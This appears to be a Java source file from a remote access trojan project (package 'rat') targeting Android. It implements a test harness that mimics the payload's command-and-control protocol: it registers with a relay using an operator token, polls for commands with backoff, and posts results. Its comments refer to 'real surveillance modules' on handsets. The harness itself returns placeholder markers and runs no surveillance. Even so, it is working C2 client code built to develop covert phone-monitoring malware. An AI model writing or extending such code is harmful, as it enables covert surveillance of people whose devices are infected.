package com.gna.rat;

import org.json.JSONObject;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.Scanner;

/**
 * Host-side harness that speaks the exact same wire protocol as the Android
 * payload.
 *
 * It exists so the relay/console side of the system can be exercised from a
 * build machine without a physical handset: the harness registers, polls,
 * dispatches to the same command names the payload uses, and posts results
 * back. Any change to the protocol that breaks the real payload breaks this
 * harness too, and vice versa.
 *
 * It is NOT the payload. The real surveillance modules need Android APIs, so
 * on the host the harness answers with a marker showing which module would
 * have run.
 *
 * Usage:
 *   java -cp classes Harness <relayUrl> <operatorToken> [deviceId]
 */
public final class Harness {

    private static final int CONNECT_TIMEOUT_MS = 15000;
    private static final int READ_TIMEOUT_MS = 30000;

    public static void main(String[] args) throws Exception {
        if (args.length < 2) {
            System.out.println("usage: Harness <relayUrl> <operatorToken> [deviceId]");
            System.exit(2);
        }
        String base = args[0].replaceAll("/+$", "");
        String token = args[1];
        String deviceId = args.length > 2 ? args[2]
                : "harness-" + java.util.UUID.randomUUID();

        System.out.println("[harness] relay=" + base + " device=" + deviceId);

        JSONObject reg = post(base + "/register", token, new JSONObject()
                .put("device_id", deviceId)
                .put("model", "Host-Harness")
                .put("sdk", 34)
                .put("android_release", "harness")
                .put("manufacturer", "none")
                .put("battery", 100)
                .put("session_token", token));
        System.out.println("[harness] register -> " + reg);

        int idle = 0;
        int interval = 5;
        int max = 60;

        while (true) {
            JSONObject poll = post(base + "/poll", token, new JSONObject()
                    .put("device_id", deviceId)
                    .put("battery", 100));

            org.json.JSONArray cmds = poll.optJSONArray("commands");
            if (cmds == null || cmds.length() == 0) {
                idle++;
                if (idle >= 4 && interval < max) {
                    interval = Math.min(interval * 2, max);
                    System.out.println("[harness] idle, backing off to " + interval + "s");
                }
            } else {
                idle = 0;
                interval = 5;
                for (int i = 0; i < cmds.length(); i++) {
                    JSONObject c = cmds.getJSONObject(i);
                    int cmdId = c.optInt("cmd_id");
                    String type = c.optString("cmd_type");
                    String arg = c.optString("cmd_arg");
                    System.out.println("[harness] cmd " + cmdId + ": " + type + " " + arg);

                    JSONObject payload = new JSONObject();
                    try {
                        payload.put("executed_by", "host-harness");
                        payload.put("module", type);
                        payload.put("note", "would run the Android module of this name");
                        payload.put("cmd_arg", arg);
                    } catch (Exception e) {
                        payload.put("error", String.valueOf(e.getMessage()));
                    }

                    post(base + "/result", token, new JSONObject()
                            .put("cmd_id", cmdId)
                            .put("device_id", deviceId)
                            .put("status", "ok")
                            .put("payload", payload.toString()));
                    System.out.println("[harness] cmd " + cmdId + ": result posted");
                }
            }
            Thread.sleep(interval * 1000L);
        }
    }

    private static JSONObject post(String url, String token, JSONObject body)
            throws Exception {
        HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
        try {
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(CONNECT_TIMEOUT_MS);
            conn.setReadTimeout(READ_TIMEOUT_MS);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
            if (token != null && !token.isEmpty()) {
                conn.setRequestProperty("X-Operator-Token", token);
            }
            byte[] raw = body.toString().getBytes(StandardCharsets.UTF_8);
            conn.setFixedLengthStreamingMode(raw.length);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(raw);
            }
            int code = conn.getResponseCode();
            java.io.InputStream is = (code >= 200 && code < 300)
                    ? conn.getInputStream() : conn.getErrorStream();
            String text = "";
            if (is != null) {
                try (Scanner sc = new Scanner(is, "UTF-8")) {
                    text = sc.useDelimiter("\\A").hasNext() ? sc.next() : "";
                }
            }
            return new JSONObject(text);
        } finally {
            conn.disconnect();
        }
    }
}
